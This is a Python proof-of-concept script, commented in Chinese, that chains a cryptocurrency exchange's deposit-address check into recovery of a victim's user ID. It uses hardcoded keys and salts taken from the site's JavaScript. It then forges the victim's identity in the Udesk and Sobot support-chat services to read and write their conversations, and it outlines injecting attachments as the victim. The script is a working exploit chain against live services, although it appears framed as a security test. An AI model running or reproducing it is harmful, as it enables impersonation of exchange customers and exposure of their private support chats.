#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
yubit（及同构品牌站）充值地址 -> 内部 uid -> Udesk/Sobot 客服身份 端到端验证
前置:
  TOK    : 任意自注册普通账号的 auth_token（无需 KYC/2FA）
  ADDR   : 目标用户的一个充值地址（半公开：链上/转账截图/工单/社群可见）
  CONFIG : 该链的 token_config_id（TRC20/USDT 实测 26；服务端实测忽略）
判据:
  1) code==0 且 data.internal_address==true、data.user_id 为 base64 的 AES-128-ECB 密文
  2) 解出纯数字 uid；随机 checksum 合法地址应回 internal_address=false/user_id=null（阴性对照）
  3) 仅用该 uid 自签 Udesk，得 access_token/user_id；全新 Session+新 nonce 重签得同一配对
  4) Sobot getLastSession 返回 uid == md5(sysNum+partnerId)
失败常见原因:
  - 未登录/掉登录 -> {"code":26200007,...auth verify fail}
  - 客服白标域被出口代理制造 TLS EOF 假阴性 -> 必须直连（trust_env=False / --noproxy '*'）
    入口不可直连时走 CDN 回源 IP + Host 头
  - 前端 bundle 更新导致盐/密钥/ID 轮换 -> 重新从站点 JS 搜 web_token / partnerid / signature
"""
import base64
import hashlib
import hmac
import json
import random
import string
import time

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

TOK = "<任意普通账号 auth_token>"
ADDR = "<目标充值地址>"
CONFIG_ID = 26

# 前端公开 bundle 里的硬编码值（换站/换构建必须重新提取）
UID_KEY = b"vA7#7J#u&K#^eyZbUtSD3PYmFmbJWz$v"      # md5 后作 AES-128-ECB 密钥
UDESK_BASE = "https://1359545.s2.udesk.cn"
UDESK_WEB_PLUGIN_ID = "48839"
UDESK_COMPANY_CODE = "1g9b9fj0"
UDESK_SALT = "288958d00bdda5b3519df94dd362e967"
SOBOT_BASE = "https://sg.sobot.com"
SOBOT_SYS_NUM = "a7fa97786c614c0d9acb34afd243f1dc"
SOBOT_HMAC_KEY = "sobot*&^%$#@!"

S = requests.Session()
S.trust_env = False  # 避免本机 mitm/系统代理把白标域打出 TLS 假阴性


def p(*a):
    print(*a, flush=True)


# ---------------------------------------------------------------- 1) 地址 -> uid
r = S.post(
    "https://www.yubit.com/mapi/cht-asset-withdraw/valid/private/v1/withdraw-address-internal-check",
    json={"address": ADDR, "token_config_id": CONFIG_ID},
    headers={"platform": "pcweb", "Content-Type": "application/json"},
    cookies={"auth_token": TOK},
    timeout=25,
)
p("[1] oracle", r.status_code, r.text[:300])
data = r.json().get("data") or {}
# 阴性对照：internal_address=False / user_id=None 说明地址不属于本站
assert data.get("internal_address") is True, "not an internal address (or oracle changed)"
ct = data["user_id"]

key = hashlib.md5(UID_KEY).digest()
uid = unpad(AES.new(key, AES.MODE_ECB).decrypt(base64.b64decode(ct)), 16).decode()
p("[1] uid =", uid)
assert uid.isdigit(), "decrypted value is not a numeric uid"

# ---------------------------------------------------------------- 2) uid -> Udesk
def udesk_sign(tok):
    nonce = "".join(random.choice(string.ascii_letters + string.digits) for _ in range(32))
    ts = str(int(time.time() * 1000))
    raw = "nonce=%s&timestamp=%s&web_token=%s&%s" % (nonce, ts, tok, UDESK_SALT)
    return nonce, ts, hashlib.sha1(raw.encode()).hexdigest().upper()


nonce, ts, sig = udesk_sign(uid)
u = S.post(
    UDESK_BASE + "/cs/im/client/im_user",
    data={
        "web_plugin_id": UDESK_WEB_PLUGIN_ID,
        "company_code": UDESK_COMPANY_CODE,
        "web_token": uid,
        "nonce": nonce,
        "timestamp": ts,
        "signature": sig,
        "device_type": "web",
        "ud_check_cookie": "true",
        "ud_check_ws": "true",
        "language": "en",
        "_ck": "0",
    },
    timeout=30,
).json()
iu = u["im_user"]
p("[2] udesk user_id =", iu["user_id"], "access_token =", iu["access_token"][:8] + "<REDACTED>")

# ---------------------------------------------------------------- 3) 读写 Udesk pre-session
params = {
    "access_token": iu["access_token"],
    "user_id": iu["user_id"],
    "customer_id": iu["user_id"],
    "session_key": "",
    "web_plugin_id": UDESK_WEB_PLUGIN_ID,
    "company_code": UDESK_COMPANY_CODE,
}
p("[3] read pre-session:", S.get(UDESK_BASE + "/cs/im/client/im/pre_sessions/msg", params=params, timeout=30).text[:300])

# 写入纯文本标记（仅自控身份自建标记，勿用于污染真实用户会话）
MARK = "[SECURITY TEST %s] pre-session uid-key chain probe" % ("".join(random.choice(string.hexdigits.lower()) for _ in range(8)))
msg = json.dumps({"type": "text", "data": {"content": MARK}}, separators=(",", ":"))
w = S.post(
    UDESK_BASE + "/cs/im/client/im/pre_sessions/msg",
    data={
        "msg": msg,
        "msg_id": "".join(random.choice("0123456789abcdef") for _ in range(32)),
        "customer_id": iu["user_id"],
        "session_key": "",
        "access_token": iu["access_token"],
        "user_id": iu["user_id"],
        "web_plugin_id": UDESK_WEB_PLUGIN_ID,
        "company_code": UDESK_COMPANY_CODE,
    },
    timeout=30,
).json()
p("[3] write:", w)
# 回读闭环：全新 Session + 全新 nonce 重签同一 uid，应得到同一 access_token 并能读回 MARK
nonce, ts, sig = udesk_sign(uid)
u2 = S.post(
    UDESK_BASE + "/cs/im/client/im_user",
    data={
        "web_plugin_id": UDESK_WEB_PLUGIN_ID, "company_code": UDESK_COMPANY_CODE,
        "web_token": uid, "nonce": nonce, "timestamp": ts, "signature": sig,
        "device_type": "web", "language": "en",
    },
    timeout=30,
).json()["im_user"]
p("[3] resign same pair:", u2["user_id"] == iu["user_id"] and u2["access_token"] == iu["access_token"])
p("[3] readback:", S.get(
    UDESK_BASE + "/cs/im/client/im/pre_sessions/msg",
    params={**params, "access_token": u2["access_token"]}, timeout=30,
).text[:400])

# 可选：附件注入 + 匿名代签下载
# 匿名 POST /spa1/upload_base64_file {"key":"<name>.png","marking":"client.chat_upload","img_base64":"<bytes>"}
#   -> data.src ；以受害者身份发 {"type":"image","data":{"url":src}} ；再匿名 POST /spa1/attachments
#   attachment[qiniu_key]=chat_upload/<...> 取预签名 URL，GET 校验 sha256 与写入一致。

# ---------------------------------------------------------------- 4) uid -> Sobot
suid = hashlib.md5((SOBOT_SYS_NUM + uid).encode()).hexdigest()
ls = S.get(
    SOBOT_BASE + "/chat-visit/user/getLastSession",
    params={"partnerId": uid, "companyId": SOBOT_SYS_NUM},
    timeout=30,
).json()
p("[4] sobot uid =", suid, "getLastSession =", ls.get("data"))


def visitor_params(path, d):
    d = dict(d)
    d["timestamp"] = int(time.time() * 1000)
    raw = path + "".join(str(d[k]) for k in sorted(d))
    d["visitorSign"] = hmac.new(SOBOT_HMAC_KEY.encode(), raw.encode(), hashlib.sha256).hexdigest()
    return d


init = S.post(
    SOBOT_BASE + "/chat-visit/user/init/v7",
    data=visitor_params("/chat-visit/user/init/v7",
                        {"sysNum": SOBOT_SYS_NUM, "partnerId": uid, "email": "", "language": "en"}),
    timeout=30,
).json()
p("[4] init/v7:", json.dumps(init)[:400])
cid = (ls.get("data") or {}).get("lastCid") or init.get("cid")
if cid:
    p("[4] chat detail:", S.post(
        SOBOT_BASE + "/chat-web/user/v2/getChatDetailByCid",
        data=visitor_params("/chat-web/user/v2/getChatDetailByCid", {"cid": cid, "uid": suid}),
        timeout=30,
    ).text[:400])
    # 红线：仅建连证明身份成立，不要向真实用户会话发送消息
    p("[4] chatconnect:", S.post(
        SOBOT_BASE + "/chat-web/user/v2/chatconnect",
        data=visitor_params("/chat-web/user/v2/chatconnect", {"puid": suid, "uid": suid, "cid": cid}),
        timeout=30,
    ).text[:300])